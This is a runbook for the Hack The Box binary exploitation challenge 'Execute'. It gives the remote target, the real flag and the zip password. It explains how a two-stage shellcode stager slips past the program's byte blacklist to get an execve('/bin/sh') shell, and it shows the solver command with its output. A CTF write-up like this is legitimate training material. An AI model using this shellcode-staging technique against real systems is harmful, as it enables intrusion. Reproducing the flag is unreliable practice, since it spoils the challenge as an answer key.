# Execute :  RUNBOOK.md
## Operational Guide

### Challenge Overview
- **Challenge:** Execute (Easy, 4.8★, 260 XP)
- **Category:** Binary Exploitation (pwn)
- **Target:** `154.57.164.75:30983`
- **Flag:** `HTB{627a1c37099baa54ef3b750fab38910b}`
- **Zip password:** `hackthebox`
- **Provided files:** `execute.c`, `execute` (ELF64 PIE, x86-64), `flag.txt` (local placeholder)

### Vulnerability Summary
1. **Stack execution (`-z execstack`):** the compiled binary marks the stack executable.
2. **Code injection:** `read(0, buf, 60)` fills `char buf[62]`, then `((void(*)())buf)()` jumps into and executes our bytes directly.
3. **Byte blacklist:** `check()` rejects input containing any of 16 bytes:
   `3b 54 62 69 6e 73 68 f6 d2 c0 5f c9 66 6c 61 67`
   (i.e. `; T b i n s h f6 d2 c0 _ c9 f l a g`) :  this blocks `/bin/sh`, `flag`, and the `execve` syscall number `0x3b`.
4. **The bypass:** the blacklist only guards the *first* `read(0, buf, 60)`. Our first-stage shellcode can issue its own `read()` to pull a **second, unrestricted** payload onto the executable stack and jump to it. That second stage never passes through the check.

### Exploit Approach (two-stage stager)
- **Stage 1 (34 bytes, blacklist-clean):**
  `read(0, rsp+0x80, 0x1000); add rsp,0x80; jmp rsp`
  :  reads Stage 2 into a buffer just above the current stack pointer and jumps there.
- **Stage 2 (27 bytes, unrestricted):** `execve("/bin/sh", NULL, NULL)` → interactive shell.
- Flow: send Stage 1 only → `main` reads 34 B, check passes, calls Stage 1 → Stage 1 blocks in its own `read()` waiting for Stage 2 → send Stage 2 → shell.

### File Locations
- Challenge source: `/home/scop/Documents/htb-execute/execute.c` (from the zip)
- Working solver: `/home/scop/Documents/htb-execute/solve.py`
- Staging bytes: `s1.bin` (34 B), `s2.bin` (27 B) in `/home/scop/Documents/htb-execute/`
- Working directory: `/home/scop/Documents/htb-execute/`

### Step-by-Step Execution
1. **Extract the challenge zip** (password: `hackthebox`):
   ```bash
   cd /home/scop/.hermes/cache/scratch/htb-execute
   unzip -P hackthebox /home/scop/Downloads/a12c73a8-fd5f-49c1-b662-33926850972c.zip
   ```
2. **Run the solver against the remote:**
   ```bash
   cd /home/scop/Documents/htb-execute
   python3 solve.py 154.57.164.75 30983 "id; cat flag.txt"
   ```
3. **Expected output:**
   ```
   uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
   HTB{627a1c37099baa54ef3b750fab38910b}
   ```
4. **Submit the flag** on the challenge page.

### Dependencies
- `python3` (standard library only :  no pwntools required)

### Notes / Gotchas
- **Do not** send Stage 1 and Stage 2 in one write: `main`'s `read(0, buf, 60)` would swallow Stage 2 and the blacklist would reject it (Stage 2 contains forbidden bytes). Send Stage 1, wait, then Stage 2.
- **Encoding must be verified.** `lea rsi,[rsp+0x80]` assembles to `48 8d b4 24 80 00 00 00` (disp32 form). A hand-written `48 8d 74 24 80` uses disp8 = **−128**, i.e. `rsp−0x80`, and silently misbehaves. Likewise `add rsp,0x80` must be imm32 `48 81 c4 80 00 00 00`; `48 83 c4 80` uses imm8 `0x80` = **−128**. Always assemble with `nasm` and compare bytes.
- The binary has a stack canary, but the exploit does not overflow `buf` (`read` is 60 into 62), so the canary is irrelevant.
- Local `flag.txt` is a placeholder (`HTB{f4k3_fl4g_4_t35t1ng}`); the real flag comes from the remote `/home/ctf/flag.txt`.
